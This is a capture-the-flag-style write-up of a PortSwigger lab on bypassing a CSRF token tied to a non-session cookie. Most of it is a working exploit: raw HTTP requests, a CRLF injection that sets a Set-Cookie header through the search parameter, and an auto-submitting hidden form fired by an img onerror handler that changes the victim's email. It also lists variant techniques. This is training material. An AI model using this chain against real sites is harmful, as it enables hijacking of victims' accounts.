# LAB: CSRF where token is tied to non-session cookie

|                             |                                                                                                                                 |
| --------------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| **Topic**                   | Cross-site request forgery (CSRF)                                                                                              |
| **Difficulty**              | Practitioner                                                                                                                   |
| **Date**                    | 2026-12-03                                                                                                                     |
| **Time**                    |      ~110                                                                                                                           |
| **Solved without solution** | yes                                                                                                                             |
| **Link**                    | [lab-token-tied-to-non-session-cookie](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie) |

## 1. Objective

Exploit a Cross-Site Request Forgery (CSRF) vulnerability in an application where anti-CSRF token validation requires a secondary tracking cookie (`csrfKey`), bypassing protection by injecting a valid, matching `csrfKey` cookie into the victim's browser via a HTTP header injection (CRL / cookie injection) vulnerability before submitting the forged form.

## 2. Surface

- State-changing endpoint: Email change functionality (`POST /my-account/change-email`).
- Secondary injection vector: Search or parameter reflection endpoint allowing cookie setting via response headers (e.g., HTTP Header Injection / CRLF / `Set-Cookie`).
- Defensive controls: Anti-CSRF token parameter (`csrf`) verified against a custom tracking cookie (`csrfKey`), but neither bound to the primary session identifier (`session`).

## 3. Hypothesis

If the server validates that the submitted `csrf` parameter matches the value of a secondary `csrfKey` cookie, but fails to tie the `csrfKey` cookie to the main `session` cookie, an attacker can obtain a valid `(csrf, csrfKey)` pair from their own session. By leveraging a secondary cookie injection vector (such as a search query setting a cookie), the attacker can force the victim's browser to set the attacker's `csrfKey` cookie and subsequently submit the matching `csrf` token parameter.

## 4. Payload that worked

Request
```http
GET /exploit HTTP/2
Host: exploit-<host>.exploit-server.net
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://exploit-<host>.exploit-server.net/
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
---
GET /?search=test%0d%0aSet-Cookie:%20csrfKey=3EshrqVBIM9S4O7EZbMdE1fCCAjrnNDs%3b%20Secure%3b%20SameSite=None HTTP/2
Host: <host>.web-security-academy.net
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US,en;q=0.9
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Sec-Ch-Ua-Mobile: ?0
Accept: image/jxl,image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: image
Sec-Fetch-Storage-Access: none
Referer: https://exploit-<host>.exploit-server.net/
Accept-Encoding: gzip, deflate, br
Priority: u=2, i
---
POST /my-account/change-email HTTP/2
Host: <host>.web-security-academy.net
Cookie: session=sess; csrfKey=3EshrqVBIM9S4O7EZbMdE1fCCAjrnNDs
Content-Length: 60
Cache-Control: max-age=0
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Origin: https://exploit-<host>.exploit-server.net
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: document
Referer: https://exploit-<host>.exploit-server.net/
Accept-Encoding: gzip, deflate, br
Priority: u=0, i

email=pwned%40evil.net&csrf=s03rW62jEIgo5O4dtuzIxQoUW0KJYwpn
```
Response
```http
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Server: Academy Exploit Server
Content-Length: 495

<form action="https://<host>.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.net">
  <input type="hidden" name="csrf" value="s03rW62jEIgo5O4dtuzIxQoUW0KJYwpn">
</form>

<img src="https://<host>.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=3EshrqVBIM9S4O7EZbMdE1fCCAjrnNDs%3b%20Secure%3b%20SameSite=None"
     onerror="document.forms[0].submit()">
----
HTTP/2 200 OK
Set-Cookie: LastSearchTerm=test
Set-Cookie: csrfKey=3EshrqVBIM9S4O7EZbMdE1fCCAjrnNDs; Secure; SameSite=None; Secure; HttpOnly
Set-Cookie: session=IXuaJCnwuD2S3IKlVZeAA43gMC205woK; Secure; HttpOnly; SameSite=None
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 6512
---
HTTP/2 302 Found
Location: /my-account?id=wiener
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

## 5. Why it works

1. **HTTP Header Injection / Cookie Forcing:** The search endpoint fails to sanitize CRLF characters (`%0d%0a`) in input parameters when reflecting values into response headers. This allows an attacker to inject a `Set-Cookie` header and force the victim's browser to accept a known `csrfKey` cookie (`csrfKey=3EshrqVBIM9S4O7EZbMdE1fCCAjrnNDs`).
2. **Missing Session-to-Key Binding:** The server verifies that the submitted `csrf` form parameter matches the value associated with the `csrfKey` cookie, but fails to validate whether `csrfKey` belongs to the victim's primary session cookie (`session`).
3. **Chained Execution via Error Handler:** Loading the malformed search URL inside an `<img>` tag triggers the HTTP response containing the injected `Set-Cookie` header. Since the URL does not return a valid image, the `onerror` event handler executes immediately after the cookie is set, automatically submitting the forged `POST` form with the matching `csrf` token parameter.

## 6. What I tried that failed

- Attempting to set `document.cookie` directly via client-side JavaScript on the attacker's domain failed because browsers enforce strict Same-Origin Policy (SOP) rules, preventing cross-origin script execution from writing cookies for the target domain.
- Submitting a form with a valid `csrf` token without injecting the corresponding `csrfKey` cookie failed because the server rejected the request due to a mismatch between the token and the victim's existing `csrfKey` cookie.

## 7. In a real target (bounty translation)

- Where it shows up: Multi-component web applications where anti-CSRF measures use independent tracking cookies (e.g., Double Submit or key-token pairs) alongside subdomains or endpoints vulnerable to HTTP header injection / CRLF / cookie forcing.
- Quick detection: Testing whether changing the session cookie breaks CSRF validation while keeping `csrf` and `csrfKey` identical, followed by hunting for cookie injection endpoints on the domain.
- Impact: Full CSRF defense bypass, enabling unauthenticated state changes against authenticated victim sessions.
- In the report: Document the lack of session-to-CSRF-key binding, demonstrate the cookie injection behavior, and recommend binding anti-CSRF tokens strictly to the main authenticated session store.

## 8. Bypass / variants noticed

- Leveraging HTTP Header Injection / CRLF vulnerabilities across any unauthenticated GET endpoint (such as redirectors or language selectors) to manipulate domain cookies when search functions are not available.
- Exploiting HTTP Parameter Pollution (HPP) or subdomain cookie tossing (`Domain=.target.com`) when subdomains permit setting domain-wide cookies accessible by the main application.
  
## 9. Takeaway

Anti-CSRF tokens must be strictly bound to the primary user session cookie. Using secondary, unauthenticated cookies (`csrfKey`) to validate CSRF tokens introduces severe security flaws whenever any part of the domain is vulnerable to cookie manipulation or header injection.
